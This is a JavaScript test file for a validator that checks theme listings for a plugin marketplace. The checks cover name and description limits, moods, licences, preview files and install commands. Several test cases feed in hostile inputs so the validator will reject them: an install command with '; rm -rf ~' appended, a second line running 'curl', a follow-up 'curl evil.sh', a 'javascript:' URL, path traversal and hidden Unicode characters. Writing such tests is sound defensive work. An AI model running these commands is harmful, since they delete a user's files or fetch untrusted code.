import assert from "node:assert/strict";
import { test } from "node:test";
import { checkListing } from "./rules.mjs";

const place = {
  login: "winchxyz",
  slug: "tide-line",
  files: ["theme.json", "preview.webp", "preview.svg"],
};
const valid = () => ({
  name: "Tide Line",
  description: "A low view from the beach that follows your clock.",
  creator: {
    name: "winchxyz",
    github: "winchxyz",
    url: "https://winchxyz.github.io/backdropkit/",
  },
  collection: "Backdrop Kit",
  repo: "winchxyz/backdropkit",
  path: "docs/themes/tide-line.zip",
  commit: "bfd77ac1f383dfc7724eca60c8420fd2c664b5c0",
  license: "MIT",
  motion: "animated",
  appearance: "both",
  platforms: ["desktop"],
  moods: ["calm", "nature"],
  install: { link: "https://winchxyz.github.io/backdropkit/" },
  access: ["look", "session", "chat"],
  checked: "2026-12-23",
  preview: "license",
  addedBy: "library",
});
const withCommand = (command, then) => ({
  ...valid(),
  install: { command, ...(then && { then }) },
});
const good =
  "claude plugin install tide-line --marketplace winchxyz/backdropkit";

test("a complete listing is valid", () => {
  assert.deepEqual(checkListing(valid(), place), []);
  assert.deepEqual(checkListing(withCommand(good, "/neon rooftop"), place), []);
});

test("a listing without a picture is valid", () => {
  const { preview, ...plain } = valid();
  assert.deepEqual(
    checkListing(plain, { ...place, files: ["theme.json"] }),
    [],
  );
});

const cases = {
  "folder doesn't match the creator": [
    { creator: { name: "Someone", github: "someone" } },
    /creators\/someone\//,
  ],
  "name over 40 characters": [{ name: "x".repeat(41) }, /name.*40/],
  "description over 160 characters": [
    { description: "x".repeat(161) },
    /description.*160/,
  ],
  "unknown mood": [{ moods: ["cosy"] }, /moods.*calm/],
  "four moods": [{ moods: ["calm", "focus", "nature", "space"] }, /moods/],
  "repeated mood": [{ moods: ["calm", "calm"] }, /moods/],
  "insecure link": [
    { install: { link: "http://example.com/" } },
    /install.*https/,
  ],
  "script link": [
    { creator: { name: "w", github: "winchxyz", url: "javascript:alert(1)" } },
    /creator.url.*https/,
  ],
  "short commit": [{ commit: "bfd77ac" }, /commit.*40/],
  "unknown field": [{ stars: 5 }, /stars/],
  "path that leaves the repository": [{ path: "../other" }, /path/],
  "bad repository": [{ repo: "https://github.com/a/b" }, /repo/],
  "unknown access": [{ access: ["everything"] }, /access/],
  "no access": [{ access: [] }, /access/],
  "impossible date": [{ checked: "2026-13-40" }, /checked/],
  "text that turns around": [{ name: "\u202Eevil" }, /"name"/],
  "invisible text": [{ description: "\u200B" }, /"description"/],
  "a second install": [
    withCommand(good, "/plugin install other-plugin"),
    /install\.then/,
  ],
  "nothing to install": [{ install: {} }, /install/],
  "both a command and a link": [
    { install: { command: good, link: "https://example.com/" } },
    /install/,
  ],
  "command for another repository": [
    withCommand("claude plugin install tide-line --marketplace evil/repo"),
    /install.*winchxyz\/backdropkit/,
  ],
  "command with more after it": [
    withCommand(good + "; rm -rf ~"),
    /install.*command/,
  ],
  "command on two lines": [withCommand(good + "\ncurl x"), /install.*command/],
  "follow-up that isn't a slash command": [
    withCommand(good, "curl evil.sh"),
    /install.then/,
  ],
  "picture shown under a license that doesn't allow it": [
    { license: "PolyForm-Noncommercial-1.0.0" },
    /preview.*creator/,
  ],
  "unknown kind of picture": [{ previewShows: "poster" }, /previewShows/],
  "missing name": [{ name: undefined }, /name/],
  "wrong type": [{ moods: "calm" }, /moods/],
};
for (const [title, [change, message]] of Object.entries(cases))
  test(title, () => {
    const problems = checkListing({ ...valid(), ...change }, place);
    assert.equal(problems.length, 1, problems.join("\n") || "no problem found");
    assert.match(problems[0], message);
  });

test("the theme folder must be a plain name", () => {
  const problems = checkListing(valid(), { ...place, slug: "Tide_Line" });
  assert.match(problems.join(), /folder/);
});
test("a picture that already shows the app", () => {
  assert.deepEqual(
    checkListing({ ...valid(), previewShows: "app" }, place),
    [],
  );
});
test("a picture needs a reason", () => {
  const { preview, ...data } = valid();
  assert.match(checkListing(data, place).join(), /preview.*license.*creator/);
});
test("a reason needs a picture, and motion needs a still", () => {
  assert.match(
    checkListing(valid(), { ...place, files: ["theme.json"] }).join(),
    /preview\.webp/,
  );
  assert.match(
    checkListing(valid(), {
      ...place,
      files: ["theme.json", "preview.svg"],
    }).join(),
    /preview\.webp/,
  );
});
test("extra files are refused", () => {
  const files = [...place.files, "install.sh"];
  assert.match(
    checkListing(valid(), { ...place, files }).join(),
    /install\.sh/,
  );
});
test("something that isn't an object is one clear problem", () => {
  for (const data of [null, [], "x"])
    assert.equal(checkListing(data, place).length, 1);
});
